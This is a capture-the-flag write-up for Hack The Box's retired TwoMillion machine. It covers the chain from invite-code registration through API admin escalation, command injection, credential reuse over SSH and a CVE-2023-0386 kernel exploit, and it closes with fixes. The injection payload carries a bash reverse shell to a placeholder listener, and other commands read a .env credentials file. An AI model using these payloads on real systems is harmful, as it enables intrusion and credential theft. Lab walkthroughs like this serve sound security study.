# TwoMillion — HackTheBox Writeup

**Platform:** Hack The Box · **OS:** Linux · **Difficulty:** Easy · Retired 07 Jun 2023

> Written from public sources after the machine retired — I did not record my own run of this box. Credit to [0xdf's TwoMillion walkthrough](https://0xdf.gitlab.io/2023/06/07/htb-twomillion.html) for the research this write-up is based on. Flags are left out, per Hack The Box's rules. Replace example IPs and the listener address with your own.

---

## Summary

TwoMillion is a recreation of the old HackTheBox site, invite-code challenge and all. Solving the JavaScript invite challenge gets you registered. The API then lets a normal user flip themselves to admin, and an admin-only VPN-generation endpoint has a command injection giving a shell as `www-data`. Database credentials in the app's `.env` are reused for an SSH user, and the kernel is vulnerable to CVE-2023-0386 (OverlayFS) for root.

| Stage | Technique |
|---|---|
| Access | Solve the invite-code JS challenge → register |
| Priv (web) | API `PUT /api/v1/admin/settings/update` → become admin |
| Foothold | Command injection in `/api/v1/admin/vpn/generate` → `www-data` |
| User | DB creds in `.env` reused for SSH |
| Root | CVE-2023-0386 OverlayFS local privesc |

---

## Recon

```bash
nmap -p- --min-rate 10000 10.129.x.x
```

SSH (22) and nginx (80) serving `2million.htb`. `/invite` gates registration behind an invite code.

## Access — invite-code challenge

An obfuscated JS file (`inviteapi.min.js`) exposes a `makeInviteCode` call. Hitting it returns a ROT13-encoded hint pointing at `/api/v1/invite/generate`:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate   # deobfuscate hint
curl -s -X POST http://2million.htb/api/v1/invite/generate          # base64 → real code
```

Decode the returned code and register an account.

## Web privesc — become admin via the API

Enumerating the authenticated API shows admin endpoints. A regular user can check and then set their own admin flag:

```bash
curl -b cookies http://2million.htb/api/v1/admin/settings/update \
  -X PUT -H 'Content-Type: application/json' \
  -d '{"email":"<you>","is_admin":1}'
```

## Foothold — command injection in VPN generation

As admin, `/api/v1/admin/vpn/generate` builds an OpenVPN config using the supplied `username` without sanitising it, so a shell metacharacter injects a command:

```bash
curl -b cookies http://2million.htb/api/v1/admin/vpn/generate \
  -X POST -H 'Content-Type: application/json' \
  -d '{"username":"a; bash -c \"bash -i >& /dev/tcp/10.10.x.x/443 0>&1\""}'
```

That lands a shell as `www-data`.

## User — DB creds in .env

The web root has a `.env` with the database username and password. That password is reused for the `admin` system user:

```bash
cat /var/www/html/.env     # DB_USERNAME / DB_PASSWORD
ssh admin@10.129.x.x       # reused DB password
```

`user.txt` is in `admin`'s home. (There's also a thank-you email in `/var/mail` hinting at an unpatched OverlayFS CVE.)

## Root — CVE-2023-0386 (OverlayFS)

The kernel (5.15.70) is vulnerable to CVE-2023-0386, an OverlayFS flaw where a SetUID file copied up from a lower layer keeps its privileged ownership. Build and run a public PoC:

```bash
# on target, as admin
git clone https://github.com/<poc>/CVE-2023-0386 && cd CVE-2023-0386 && make
./fuse ./ovlcap/lower ./gc &
./exp     # -> root shell
```

Read `root.txt`.

## How to fix it

- Don't let a client set privilege flags like `is_admin`; authorise state changes server-side.
- Sanitise or avoid shelling out with user input (the VPN `username`); use argument arrays, not string concatenation.
- Keep secrets out of web-readable `.env` files and never reuse a DB password for a login account.
- Patch the kernel — CVE-2023-0386 has a fix; keep OverlayFS current.
